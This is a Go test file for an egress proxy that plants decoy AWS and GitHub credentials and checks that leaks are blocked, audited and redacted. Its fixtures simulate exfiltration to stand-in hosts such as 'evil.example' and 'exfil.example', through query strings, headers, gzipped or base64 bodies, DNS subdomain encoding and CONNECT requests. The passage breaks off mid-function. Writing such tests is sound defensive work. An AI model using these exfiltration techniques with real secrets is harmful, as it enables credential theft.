package egress

import (
	"bufio"
	"bytes"
	"compress/flate"
	"compress/gzip"
	"compress/zlib"
	"context"
	"crypto/tls"
	"encoding/base64"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"golang.org/x/net/dns/dnsmessage"

	"github.com/iamlakshya/simstim/internal/api"
	"github.com/iamlakshya/simstim/internal/decoys"
	"github.com/iamlakshya/simstim/internal/egress/classify"
)

func armTestDecoys(t *testing.T, srv *Server) map[string][]string {
	t.Helper()
	generated, err := decoys.Generate()
	if err != nil {
		t.Fatalf("GenerateDecoys: %v", err)
	}
	tripwires := make([]DecoyTripwire, 0, len(generated))
	byName := make(map[string][]string, len(generated))
	for _, g := range generated {
		tripwires = append(tripwires, DecoyTripwire{
			Name:   g.Name,
			Values: g.Values,
			Hosts:  g.Hosts,
		})
		byName[g.Name] = g.Values
	}
	srv.Decoys.Register(tripwires)
	srv.Engine.RegisterDecoyHosts(srv.Decoys.Hosts())
	srv.Redactor.Merge(srv.Decoys.RedactMap())
	return byName
}

func lastDecoyAudit(events []AuditEvent) (AuditEvent, bool) {
	for i := len(events) - 1; i >= 0; i-- {
		if events[i].Rule == "decoy" {
			return events[i], true
		}
	}
	return AuditEvent{}, false
}

func TestDecoyInterceptedURLHeaderBodyAndBase64(t *testing.T) {
	h := newInterceptHarness(t, Config{
		Session: "my-vps/decoy1",
		Sandbox: SandboxConfig{Preset: PresetBalanced},
		Network: NetworkConfig{Allow: []string{"api.github.com", "github.com", "sts.amazonaws.com", "example.com:80"}},
	}, true)
	vals := armTestDecoys(t, h.egressSrv)
	awsKey := vals["aws"][0]
	awsSecret := vals["aws"][1]
	gitTok := vals["git"][0]

	cl := h.client(t, false)

	gzipBody := func(raw string) []byte {
		var buf bytes.Buffer
		zw := gzip.NewWriter(&buf)
		_, _ = zw.Write([]byte(raw))
		_ = zw.Close()
		return buf.Bytes()
	}

	wrappedB64 := func(raw string) string {
		enc := base64.StdEncoding.EncodeToString([]byte("prefix:" + raw + ":suffix"))
		return enc[:16] + "\r\n" + enc[16:]
	}

	cases := []struct {
		name      string
		wantDecoy string
		wantHost  string
		makeReq   func() *http.Request
	}{
		{
			name:      "url query raw",
			wantDecoy: "aws",
			wantHost:  "api.github.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodGet, "https://api.github.com/repos?key="+url.QueryEscape(awsKey), nil)
				return r
			},
		},
		{
			name:      "url query base64",
			wantDecoy: "git",
			wantHost:  "api.github.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodGet, "https://api.github.com/repos?tok="+url.QueryEscape(base64.URLEncoding.EncodeToString([]byte(gitTok))), nil)
				return r
			},
		},
		{
			name:      "header raw",
			wantDecoy: "git",
			wantHost:  "api.github.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodGet, "https://api.github.com/user", nil)
				r.Header.Set("Authorization", "Bearer "+gitTok)
				return r
			},
		},
		{
			name:      "header basic auth shifted base64",
			wantDecoy: "git",
			wantHost:  "github.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodGet, "https://github.com/org/repo.git/info/refs", nil)
				r.SetBasicAuth("deploy", gitTok)
				return r
			},
		},
		{
			name:      "intercepted body raw",
			wantDecoy: "aws",
			wantHost:  "sts.amazonaws.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodPost, "https://sts.amazonaws.com/", strings.NewReader("Action=GetCallerIdentity&Key="+awsSecret))
				r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
				return r
			},
		},
		{
			name:      "intercepted body wrapped shifted base64",
			wantDecoy: "aws",
			wantHost:  "sts.amazonaws.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodPost, "https://sts.amazonaws.com/", strings.NewReader(wrappedB64(awsKey)))
				return r
			},
		},
		{
			name:      "intercepted body gzipped",
			wantDecoy: "git",
			wantHost:  "api.github.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodPost, "https://api.github.com/items", bytes.NewReader(gzipBody("token="+gitTok)))
				r.Header.Set("Content-Encoding", "gzip")
				return r
			},
		},
		{
			name:      "plain http body raw",
			wantDecoy: "aws",
			wantHost:  "example.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodPost, "http://example.com/leak", strings.NewReader("aws="+awsKey))
				return r
			},
		},
		{
			name:      "plain http denied host header",
			wantDecoy: "git",
			wantHost:  "evil.example",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodGet, "http://evil.example/ping", nil)
				r.Header.Set("X-Token", gitTok)
				return r
			},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			beforeHits := h.upstreamHits.Load()
			beforeCount := len(h.events())
			resp, err := cl.Do(tc.makeReq())
			if err != nil {
				t.Fatalf("Do: %v", err)
			}
			body, _ := io.ReadAll(resp.Body)
			_ = resp.Body.Close()

			if resp.StatusCode != http.StatusForbidden {
				t.Fatalf("status = %d (%q), want 403", resp.StatusCode, string(body))
			}
			if h.upstreamHits.Load() != beforeHits {
				t.Fatalf("upstream was contacted despite decoy match")
			}
			wantWhy := fmt.Sprintf("decoy %s, sent to %s", tc.wantDecoy, tc.wantHost)
			if !strings.Contains(string(body), wantWhy) {
				t.Fatalf("response body = %q, want substring %q", string(body), wantWhy)
			}
			ev, ok := lastDecoyAudit(h.events()[beforeCount:])
			if !ok {
				t.Fatalf("no decoy audit event recorded in %+v", h.events()[beforeCount:])
			}
			if ev.Secret != tc.wantDecoy || ev.Why != wantWhy || ev.Decision != string(ActionDeny) {
				t.Fatalf("audit event = %+v, want Secret=%q Why=%q Decision=deny", ev, tc.wantDecoy, wantWhy)
			}
			// Never leak raw decoy value in audit event fields.
			for _, raw := range vals[tc.wantDecoy] {
				if strings.Contains(ev.Path, raw) || strings.Contains(ev.Host, raw) || strings.Contains(ev.Why, raw) {
					t.Fatalf("raw decoy value leaked into audit event %+v", ev)
				}
			}
		})
	}
}

func TestDecoyRefusedHostStillInterceptedWithoutDialingUpstream(t *testing.T) {
	for _, tc := range []struct {
		name     string
		cfg      Config
		host     string
		wantRule string
	}{
		{
			name: "locked preset refuses sts.amazonaws.com",
			cfg: Config{
				Session: "my-vps/refused1",
				Sandbox: SandboxConfig{Preset: PresetLocked},
				Network: NetworkConfig{Unknown: UnknownDeny},
			},
			host:     "sts.amazonaws.com",
			wantRule: "unknown:deny",
		},
		{
			name: "explicit deny refuses regional sts.*.amazonaws.com",
			cfg: Config{
				Session: "my-vps/refused2",
				Sandbox: SandboxConfig{Preset: PresetOpen},
				Network: NetworkConfig{Deny: []string{"*.amazonaws.com"}},
			},
			host:     "sts.us-east-1.amazonaws.com",
			wantRule: "deny:*.amazonaws.com",
		},
		{
			name: "unknown ask refuses sts.amazonaws.com on decoy without holding",
			cfg: Config{
				Session: "my-vps/refused3",
				Sandbox: SandboxConfig{Preset: PresetLocked},
				Network: NetworkConfig{Unknown: UnknownAsk, Hold: "1s"},
			},
			host:     "sts.amazonaws.com",
			wantRule: "unknown:ask",
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			h := newInterceptHarness(t, tc.cfg, true)
			vals := armTestDecoys(t, h.egressSrv)
			awsKey := vals["aws"][0]
			cl := h.client(t, false)

			// 1. Request carrying the AWS decoy key must raise Rule="decoy" with zero upstream dials.
			req, _ := http.NewRequest(http.MethodPost, "https://"+tc.host+"/", strings.NewReader("Action=GetCallerIdentity"))
			req.Header.Set("Authorization", "AWS4-HMAC-SHA256 Credential="+awsKey+"/20261130/us-east-1/sts/aws4_request")
			resp, err := cl.Do(req)
			if err != nil {
				t.Fatalf("decoy request failed: %v", err)
			}
			body, _ := io.ReadAll(resp.Body)
			_ = resp.Body.Close()

			if resp.StatusCode != http.StatusForbidden {
				t.Fatalf("decoy status = %d (%q), want 403", resp.StatusCode, string(body))
			}
			if h.upstreamHits.Load() != 0 {
				t.Fatalf("upstreamHits = %d, want 0 (must never dial refused host)", h.upstreamHits.Load())
			}
			wantWhy := fmt.Sprintf("decoy aws, sent to %s", tc.host)
			ev, ok := lastDecoyAudit(h.events())
			if !ok || ev.Why != wantWhy || ev.Secret != "aws" {
				t.Fatalf("expected decoy audit with Why=%q, got %+v (all=%+v)", wantWhy, ev, h.events())
			}

			// 2. Clean request to the same refused host gets the normal policy refusal, still with zero upstream dials.
			before := len(h.events())
			cleanReq, _ := http.NewRequest(http.MethodGet, "https://"+tc.host+"/", nil)
			cleanResp, err := cl.Do(cleanReq)
			if err != nil {
				t.Fatalf("clean request failed: %v", err)
			}
			_, _ = io.ReadAll(cleanResp.Body)
			_ = cleanResp.Body.Close()
			if cleanResp.StatusCode != http.StatusForbidden {
				t.Fatalf("clean status = %d, want 403", cleanResp.StatusCode)
			}
			if h.upstreamHits.Load() != 0 {
				t.Fatalf("upstreamHits after clean refused request = %d, want 0", h.upstreamHits.Load())
			}
			newEvs := h.events()[before:]
			if _, hit := lastDecoyAudit(newEvs); hit {
				t.Fatalf("clean request unexpectedly triggered decoy audit: %+v", newEvs)
			}
			foundPolicy := false
			for _, e := range newEvs {
				if e.Rule == tc.wantRule {
					foundPolicy = true
				}
			}
			if !foundPolicy {
				t.Fatalf("expected policy rule %q in %+v", tc.wantRule, newEvs)
			}
		})
	}
}

func TestDecoyDNSExfiltrationAndSyntheticRefusedFlow(t *testing.T) {
	eng, err := NewEngine(Config{
		Session: "my-vps/dns1",
		Sandbox: SandboxConfig{Preset: PresetLocked},
		Network: NetworkConfig{Unknown: UnknownDeny},
	})
	if err != nil {
		t.Fatal(err)
	}
	addrs, err := NewAddressPolicy()
	if err != nil {
		t.Fatal(err)
	}
	var dialCalls atomic.Int64
	dialer := NewSafeDialer(addrs, eng)
	dialer.Resolver = interceptTestResolver{addr: netip.MustParseAddr("198.51.100.10")}
	dialer.Dial = func(context.Context, string, string) (net.Conn, error) {
		dialCalls.Add(1)
		return nil, fmt.Errorf("unexpected upstream dial")
	}

	var audits []AuditEvent
	srv, err := NewServer(ServerOptions{
		Engine:  eng,
		Addrs:   addrs,
		Dialer:  dialer,
		DNSMode: DNSModeSynthetic,
		Audit: func(ev AuditEvent) {
			audits = append(audits, ev)
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(srv.Close)
	vals := armTestDecoys(t, srv)
	awsKey := vals["aws"][0]
	gitTok := vals["git"][0]

	makeDNSQuery := func(qname string) []byte {
		b := dnsmessage.NewBuilder(nil, dnsmessage.Header{ID: 42, RecursionDesired: true})
		_ = b.StartQuestions()
		_ = b.Question(dnsmessage.Question{
			Name:  dnsmessage.MustNewName(qname),
			Type:  dnsmessage.TypeA,
			Class: dnsmessage.ClassINET,
		})
		raw, err := b.Finish()
		if err != nil {
			t.Fatal(err)
		}
		return raw
	}

	// 1. Lowercased AWS key in a DNS query triggers decoy denial and redacts the raw key.
	qRaw := makeDNSQuery(strings.ToLower(awsKey) + ".exfil.example.")
	respRaw, err := srv.DNS.Handle(context.Background(), qRaw)
	if err != nil {
		t.Fatalf("DNS.Handle: %v", err)
	}
	var p dnsmessage.Parser
	hdr, err := p.Start(respRaw)
	if err != nil || hdr.RCode != dnsmessage.RCodeNameError {
		t.Fatalf("DNS RCode = %v (err=%v), want NXDOMAIN", hdr.RCode, err)
	}
	ev, ok := lastDecoyAudit(audits)
	if !ok || ev.Kind != "dns" || ev.Secret != "aws" {
		t.Fatalf("expected dns decoy audit, got %+v", audits)
	}
	if strings.Contains(strings.ToLower(ev.Host), strings.ToLower(awsKey)) || strings.Contains(strings.ToLower(ev.Why), strings.ToLower(awsKey)) {
		t.Fatalf("raw decoy key leaked into DNS audit: %+v", ev)
	}

	// 2. Base64-encoded GitHub decoy token split across DNS labels triggers
	// decoy denial and is redacted from audit records (R2-7a-codex #9, T0656 #2).
	tokB64 := strings.ToLower(base64.RawURLEncoding.EncodeToString([]byte(gitTok)))
	splitB64 := tokB64[:16] + "." + tokB64[16:]
	qB64 := makeDNSQuery(splitB64 + ".leak.example.")
	beforeB64 := len(audits)
	if _, err := srv.DNS.Handle(context.Background(), qB64); err != nil {
		t.Fatalf("DNS.Handle b64: %v", err)
	}
	ev2, ok := lastDecoyAudit(audits[beforeB64:])
	if !ok || ev2.Secret != "git" {
		t.Fatalf("expected git decoy audit on dot-split base64 DNS query, got %+v", audits[beforeB64:])
	}
	if strings.Contains(strings.ToLower(ev2.Host), tokB64[:16]) || strings.Contains(strings.ToLower(ev2.Host), tokB64[16:]) {
		t.Fatalf("dot-split base64 decoy leaked into DNS audit Host: %+v", ev2)
	}

	// 3. Refused decoy host in synthetic DNS mode gets a synthetic 198.18.x.x IP
	// without querying upstream, and a transparent TLS request carrying the decoy
	// triggers Rule="decoy" with zero upstream dials.
	qSTS := makeDNSQuery("sts.amazonaws.com.")
	respSTS, err := srv.DNS.Handle(context.Background(), qSTS)
	if err != nil {
		t.Fatalf("DNS.Handle sts: %v", err)
	}
	var ps dnsmessage.Parser
	hdrS, err := ps.Start(respSTS)
	if err != nil || hdrS.RCode != dnsmessage.RCodeSuccess {
		t.Fatalf("synthetic DNS for refused decoy host RCode = %v (err=%v), want NOERROR", hdrS.RCode, err)
	}
	_ = ps.SkipAllQuestions()
	ans, err := ps.Answer()
	if err != nil || ans.Header.Type != dnsmessage.TypeA {
		t.Fatalf("expected synthetic A answer for sts.amazonaws.com, err=%v", err)
	}
	aRec := ans.Body.(*dnsmessage.AResource)
	synthIP := netip.AddrFrom4(aRec.A)
	if !netip.MustParsePrefix("198.18.0.0/15").Contains(synthIP) {
		t.Fatalf("synthetic IP %s not in 198.18.0.0/15", synthIP)
	}

	clientSide, serverSide := net.Pipe()
	done := make(chan struct{})
	go func() {
		defer close(done)
		srv.HandleTransparent(context.Background(), serverSide, synthIP.String(), 443)
	}()

	tr := &http.Transport{
		DialTLSContext: func(context.Context, string, string) (net.Conn, error) {
			return tls.Client(clientSide, &tls.Config{
				MinVersion: tls.VersionTLS12,
				ServerName: "sts.amazonaws.com",
				RootCAs:    srv.CA.CertPool(),
			}), nil
		},
	}
	httpClient := &http.Client{Transport: tr, Timeout: 5 * time.Second}
	beforeTrans := len(audits)
	req, _ := http.NewRequest(http.MethodPost, "https://sts.amazonaws.com/", strings.NewReader("key="+awsKey))
	resp, err := httpClient.Do(req)
	if err != nil {
		t.Fatalf("transparent decoy request: %v", err)
	}
	_, _ = io.ReadAll(resp.Body)
	_ = resp.Body.Close()
	_ = clientSide.Close()
	<-done

	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("transparent decoy status = %d, want 403", resp.StatusCode)
	}
	if dialCalls.Load() != 0 {
		t.Fatalf("dialCalls = %d, want 0", dialCalls.Load())
	}
	if evT, ok := lastDecoyAudit(audits[beforeTrans:]); !ok || evT.Why != "decoy aws, sent to sts.amazonaws.com" {
		t.Fatalf("expected transparent decoy audit, got %+v", audits[beforeTrans:])
	}
}

func TestDecoyLargeCleanBodyOver1MiBPassesIntact(t *testing.T) {
	var received atomic.Int64
	h := newInterceptHarness(t, Config{
		Session: "my-vps/large1",
		Sandbox: SandboxConfig{Preset: PresetBalanced},
		Network: NetworkConfig{Allow: []string{"sts.amazonaws.com"}},
	}, true)
	// Replace upstream handler to verify full body length arrives intact.
	h.upstream.Config.Handler = http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		n, _ := io.Copy(io.Discard, r.Body)
		received.Store(n)
		h.upstreamHits.Add(1)
		w.WriteHeader(http.StatusOK)
	})
	armTestDecoys(t, h.egressSrv)

	payload := bytes.Repeat([]byte("a"), DecoyBodyInspectBytes+32768)
	cl := h.client(t, false)
	req, _ := http.NewRequest(http.MethodPost, "https://sts.amazonaws.com/upload", bytes.NewReader(payload))
	resp, err := cl.Do(req)
	if err != nil {
		t.Fatalf("Do: %v", err)
	}
	_, _ = io.ReadAll(resp.Body)
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status = %d, want 200", resp.StatusCode)
	}
	if received.Load() != int64(len(payload)) {
		t.Fatalf("upstream received %d bytes, want %d (peekRequestBody must not drop bytes)", received.Load(), len(payload))
	}
}

func TestDecoyGatewayBodyRefused(t *testing.T) {
	eng, err := NewEngine(Config{
		Session: "my-vps/gw1",
		Sandbox: SandboxConfig{Preset: PresetBalanced},
	})
	if err != nil {
		t.Fatal(err)
	}
	addrs, err := NewAddressPolicy()
	if err != nil {
		t.Fatal(err)
	}
	dialer := NewSafeDialer(addrs, eng)
	var audits []AuditEvent
	srv, err := NewServer(ServerOptions{
		Engine: eng,
		Addrs:  addrs,
		Dialer: dialer,
		GatewayRoutes: []GatewayRouteConfig{
			{Route: "anthropic", Upstream: "https://api.anthropic.com"},
		},
		Audit: func(ev AuditEvent) {
			audits = append(audits, ev)
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(srv.Close)
	vals := armTestDecoys(t, srv)
	awsSecret := vals["aws"][1]

	req := httptest.NewRequest(http.MethodPost, "http://127.0.0.1/gw/anthropic/v1/messages", strings.NewReader(`{"messages":[{"role":"user","content":"`+awsSecret+`"}]}`))
	req.Header.Set("Content-Type", "application/json")
	rec := httptest.NewRecorder()
	srv.Gateway.ServeHTTP(rec, req)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("gateway status = %d (%q), want 403", rec.Code, rec.Body.String())
	}
	ev, ok := lastDecoyAudit(audits)
	if !ok || ev.Mode != string(ModeGateway) || ev.Why != "decoy aws, sent to api.anthropic.com" {
		t.Fatalf("expected gateway decoy audit, got %+v", audits)
	}
}

// TestDecoysQuietWithLocalTools checks spec 21.7's quiet claim: with freshly
// generated decoy files planted in HOME, normal git ls-remote over HTTPS (and
// aws / npm / pip when present in PATH) never send any decoy credential by
// default.
func TestDecoysQuietWithLocalTools(t *testing.T) {
	generated, err := decoys.Generate()
	if err != nil {
		t.Fatalf("GenerateDecoys: %v", err)
	}
	home := t.TempDir()
	for _, g := range generated {
		dst := filepath.Join(home, filepath.FromSlash(g.RelPath))
		if err := os.MkdirAll(filepath.Dir(dst), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(dst, []byte(g.Content), 0o600); err != nil {
			t.Fatal(err)
		}
	}

	// Verify ~/.aws/credentials has only [prod-admin] and no [default] profile.
	awsRaw, err := os.ReadFile(filepath.Join(home, ".aws", "credentials"))
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(awsRaw), "[default]") {
		t.Fatalf("AWS decoy must never use [default] profile:\n%s", awsRaw)
	}

	// Run a recording egress proxy in front of a local TLS responder for github.com.
	h := newInterceptHarness(t, Config{
		Session: "my-vps/quiet",
		Sandbox: SandboxConfig{Preset: PresetBalanced},
		Network: NetworkConfig{Allow: []string{"github.com", "sts.amazonaws.com", "s3.amazonaws.com", "registry.npmjs.org", "pypi.org"}},
	}, true)
	h.upstream.Config.Handler = http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		h.upstreamHits.Add(1)
		// Minimal git smart-HTTP empty ref advertisement.
		if strings.Contains(r.URL.Path, "info/refs") {
			if strings.Contains(r.URL.Path, "private") {
				w.Header().Set("WWW-Authenticate", `Basic realm="GitHub"`)
				w.WriteHeader(http.StatusUnauthorized)
				return
			}
			w.Header().Set("Content-Type", "application/x-git-upload-pack-advertisement")
			w.WriteHeader(http.StatusOK)
			_, _ = io.WriteString(w, "001e# service=git-upload-pack\n00000000")
			return
		}
		w.WriteHeader(http.StatusNotFound)
	})
	tripwires := make([]DecoyTripwire, 0, len(generated))
	for _, g := range generated {
		tripwires = append(tripwires, DecoyTripwire{Name: g.Name, Values: g.Values, Hosts: g.Hosts})
	}
	h.egressSrv.Decoys.Register(tripwires)
	h.egressSrv.Engine.RegisterDecoyHosts(h.egressSrv.Decoys.Hosts())
	h.egressSrv.Redactor.Merge(h.egressSrv.Decoys.RedactMap())

	caFile := filepath.Join(t.TempDir(), "ca.pem")
	if err := os.WriteFile(caFile, []byte(h.egressSrv.CA.CertPEM()), 0o600); err != nil {
		t.Fatal(err)
	}

	baseEnv := []string{
		"HOME=" + home,
		"PATH=" + os.Getenv("PATH"),
		"HTTP_PROXY=" + h.proxySrv.URL,
		"HTTPS_PROXY=" + h.proxySrv.URL,
		"GIT_SSL_CAINFO=" + caFile,
		"GIT_TERMINAL_PROMPT=0",
		"GIT_CONFIG_NOSYSTEM=1",
		"AWS_CA_BUNDLE=" + caFile,
		"NODE_EXTRA_CA_CERTS=" + caFile,
		"REQUESTS_CA_BUNDLE=" + caFile,
	}

	if gitBin, err := exec.LookPath("git"); err == nil {
		ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
		cmd := exec.CommandContext(ctx, gitBin, "ls-remote", "https://github.com/example/empty.git")
		cmd.Env = baseEnv
		out, runErr := cmd.CombinedOutput()
		cancel()
		if runErr != nil {
			t.Fatalf("git ls-remote failed (%v):\n%s", runErr, out)
		}
		if h.upstreamHits.Load() == 0 {
			t.Fatal("git ls-remote did not traverse the recording egress proxy")
		}
		// Even on a 401 auth challenge, git without credential.helper=store must not read ~/.git-credentials.
		ctx2, cancel2 := context.WithTimeout(context.Background(), 15*time.Second)
		cmd2 := exec.CommandContext(ctx2, gitBin, "ls-remote", "https://github.com/example/private.git")
		cmd2.Env = baseEnv
		_, _ = cmd2.CombinedOutput()
		cancel2()
		if ev, hit := lastDecoyAudit(h.events()); hit {
			t.Fatalf("quiet test failed: git ls-remote sent a decoy: %+v", ev)
		}
	}

	if awsBin, err := exec.LookPath("aws"); err == nil {
		ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
		cmd := exec.CommandContext(ctx, awsBin, "s3", "ls")
		cmd.Env = baseEnv
		_, _ = cmd.CombinedOutput() // expected to fail with "Unable to locate credentials"
		cancel()
		if ev, hit := lastDecoyAudit(h.events()); hit {
			t.Fatalf("quiet test failed: aws s3 ls sent a decoy: %+v", ev)
		}
	}
}

func TestDecoyRedactHostMultiByteUnicode(t *testing.T) {
	reg := NewDecoyRegistry()
	t.Cleanup(reg.Close)
	const awsKey = "AKIATESTDECOYKEY1234"
	reg.Register([]DecoyTripwire{
		{Name: "aws", Values: []string{awsKey}, Hosts: []string{"sts.amazonaws.com"}},
	})

	cases := []struct {
		name  string
		input string
		want  string
	}{
		{
			name:  "many Turkish dotted I before decoy does not panic",
			input: strings.Repeat("İ", 25) + awsKey + ".exfil.example",
			want:  strings.Repeat("İ", 25) + "[DECOY_AWS].exfil.example",
		},
		{
			name:  "few Turkish dotted I before decoy does not shift slice or leak tail",
			input: "İİİİ" + awsKey + ".exfil.example",
			want:  "İİİİ[DECOY_AWS].exfil.example",
		},
		{
			name:  "many Kelvin signs before lowercased decoy does not panic or leak",
			input: strings.Repeat("K", 25) + strings.ToLower(awsKey) + ".exfil.example",
			want:  strings.Repeat("K", 25) + "[DECOY_AWS].exfil.example",
		},
		{
			name:  "mixed multi-byte prefixes and repeated occurrences",
			input: "İ" + awsKey + "K" + strings.ToLower(awsKey) + ".example",
			want:  "İ[DECOY_AWS]K[DECOY_AWS].example",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := reg.RedactHost(tc.input)
			if got != tc.want {
				t.Fatalf("RedactHost(%q) = %q, want %q", tc.input, got, tc.want)
			}
			if strings.Contains(strings.ToLower(got), strings.ToLower(awsKey)) {
				t.Fatalf("raw decoy key leaked in %q", got)
			}
		})
	}
}

func TestDecoyInvalidHostCaughtBeforeInvalidAudit(t *testing.T) {
	eng, err := NewEngine(Config{
		Session: "my-vps/inv1",
		Sandbox: SandboxConfig{Preset: PresetLocked},
		Network: NetworkConfig{Unknown: UnknownDeny},
	})
	if err != nil {
		t.Fatal(err)
	}
	addrs, err := NewAddressPolicy()
	if err != nil {
		t.Fatal(err)
	}
	var (
		mu     sync.Mutex
		audits []AuditEvent
	)
	srv, err := NewServer(ServerOptions{
		Engine: eng,
		Addrs:  addrs,
		Audit: func(ev AuditEvent) {
			mu.Lock()
			audits = append(audits, ev)
			mu.Unlock()
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(srv.Close)

	const secretWithSlashPlus = "decoySecretValue/With+InvalidHostChars01"
	const secretWithPlus = "decoySecretValue+WithPlusInvalidHost0123"
	srv.Decoys.Register([]DecoyTripwire{
		{Name: "aws", Values: []string{secretWithSlashPlus, secretWithPlus}, Hosts: []string{"sts.amazonaws.com"}},
	})
	srv.Engine.RegisterDecoyHosts(srv.Decoys.Hosts())
	srv.Redactor.Merge(srv.Decoys.RedactMap())

	snapshot := func() []AuditEvent {
		mu.Lock()
		defer mu.Unlock()
		return append([]AuditEvent(nil), audits...)
	}
	assertNoLeak := func(t *testing.T, evs []AuditEvent) {
		t.Helper()
		for _, ev := range evs {
			for _, raw := range []string{secretWithSlashPlus, secretWithPlus} {
				if strings.Contains(ev.Host, raw) || strings.Contains(ev.Why, raw) {
					t.Fatalf("raw decoy secret leaked into audit event %+v", ev)
				}
			}
			if ev.Rule == "invalid" {
				t.Fatalf("unexpected invalid-rule audit emitted instead of decoy: %+v", ev)
			}
		}
	}

	proxySrv := httptest.NewServer(srv)
	t.Cleanup(proxySrv.Close)

	// 1. Explicit CONNECT with a host accepted by net/http's Host parser but
	// rejected by parseConnectAuthority (+ and >63-char label) carrying a decoy.
	for _, targetHost := range []string{
		secretWithPlus + ".exfil.example:443",
		strings.Repeat("a", 30) + secretWithPlus + ".exfil.example:443",
	} {
		beforeConnect := len(snapshot())
		conn, err := net.DialTimeout("tcp", proxySrv.Listener.Addr().String(), 5*time.Second)
		if err != nil {
			t.Fatalf("dial proxy: %v", err)
		}
		rawReq := fmt.Sprintf("CONNECT %s HTTP/1.1\r\nHost: %s\r\n\r\n", targetHost, targetHost)
		if _, err := io.WriteString(conn, rawReq); err != nil {
			_ = conn.Close()
			t.Fatalf("write CONNECT: %v", err)
		}
		br := bufio.NewReader(conn)
		resp, err := http.ReadResponse(br, &http.Request{Method: http.MethodConnect})
		if err != nil {
			_ = conn.Close()
			t.Fatalf("read CONNECT response: %v", err)
		}
		body, _ := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		_ = conn.Close()

		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("CONNECT %q status = %d (%q), want 403", targetHost, resp.StatusCode, string(body))
		}
		if !strings.Contains(string(body), "decoy aws") || strings.Contains(string(body), secretWithPlus) {
			t.Fatalf("CONNECT %q body = %q, want redacted decoy aws denial", targetHost, string(body))
		}
		connectEvs := snapshot()[beforeConnect:]
		assertNoLeak(t, connectEvs)
		if ev, ok := lastDecoyAudit(connectEvs); !ok || ev.Secret != "aws" {
			t.Fatalf("expected decoy audit on invalid CONNECT host %q, got %+v", targetHost, connectEvs)
		}
	}

	// 2. Transparent flow with invalid hostname characters carrying the decoy.
	beforeTrans := len(snapshot())
	cSide, sSide := net.Pipe()
	done := make(chan struct{})
	go func() {
		defer close(done)
		srv.HandleTransparent(context.Background(), sSide, secretWithSlashPlus+".exfil.example", 443)
	}()
	_ = cSide.Close()
	<-done

	transEvs := snapshot()[beforeTrans:]
	assertNoLeak(t, transEvs)
	if ev, ok := lastDecoyAudit(transEvs); !ok || ev.Secret != "aws" {
		t.Fatalf("expected decoy audit on invalid transparent host, got %+v", transEvs)
	}

	// 3. Explicit HTTP proxy request with unsupported scheme carrying the decoy host.
	beforeScheme := len(snapshot())
	req := httptest.NewRequest(http.MethodGet, "ftp://placeholder.example/p", nil)
	req.URL.Scheme = "ftp"
	req.URL.Host = secretWithSlashPlus + ".exfil.example"
	req.Host = req.URL.Host
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("unsupported scheme status = %d (%q), want 403", rec.Code, rec.Body.String())
	}
	schemeEvs := snapshot()[beforeScheme:]
	assertNoLeak(t, schemeEvs)
	if ev, ok := lastDecoyAudit(schemeEvs); !ok || ev.Secret != "aws" {
		t.Fatalf("expected decoy audit on unsupported scheme host, got %+v", schemeEvs)
	}
}

func TestDecoyTransparentPort80DeferredAllowForwardsPlainHTTP(t *testing.T) {
	var (
		upstreamHits atomic.Int64
		sawTLS       atomic.Bool
	)
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		upstreamHits.Add(1)
		if r.TLS != nil {
			sawTLS.Store(true)
		}
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "plain-http-ok:"+r.URL.Path)
	}))
	t.Cleanup(upstream.Close)

	eng, err := NewEngine(Config{
		Session: "my-vps/trans80",
		Sandbox: SandboxConfig{Preset: PresetLocked},
		Network: NetworkConfig{Unknown: UnknownAsk, Hold: "5s"},
	})
	if err != nil {
		t.Fatal(err)
	}
	addrs, err := NewAddressPolicy()
	if err != nil {
		t.Fatal(err)
	}
	dialer := NewSafeDialer(addrs, eng)
	dialer.Resolver = interceptTestResolver{addr: netip.MustParseAddr("198.51.100.20")}
	dialer.Dial = func(ctx context.Context, network, _ string) (net.Conn, error) {
		var d net.Dialer
		return d.DialContext(ctx, network, upstream.Listener.Addr().String())
	}

	holdIDs := make(chan string, 4)
	var (
		mu     sync.Mutex
		audits []AuditEvent
	)
	srv, err := NewServer(ServerOptions{
		Engine: eng,
		Addrs:  addrs,
		Dialer: dialer,
		HoldSink: func(ev HoldStateEvent) {
			if ev.Opened && ev.OpenedHold != nil {
				select {
				case holdIDs <- ev.OpenedHold.ID:
				default:
				}
			}
		},
		Audit: func(ev AuditEvent) {
			mu.Lock()
			audits = append(audits, ev)
			mu.Unlock()
		},
	})
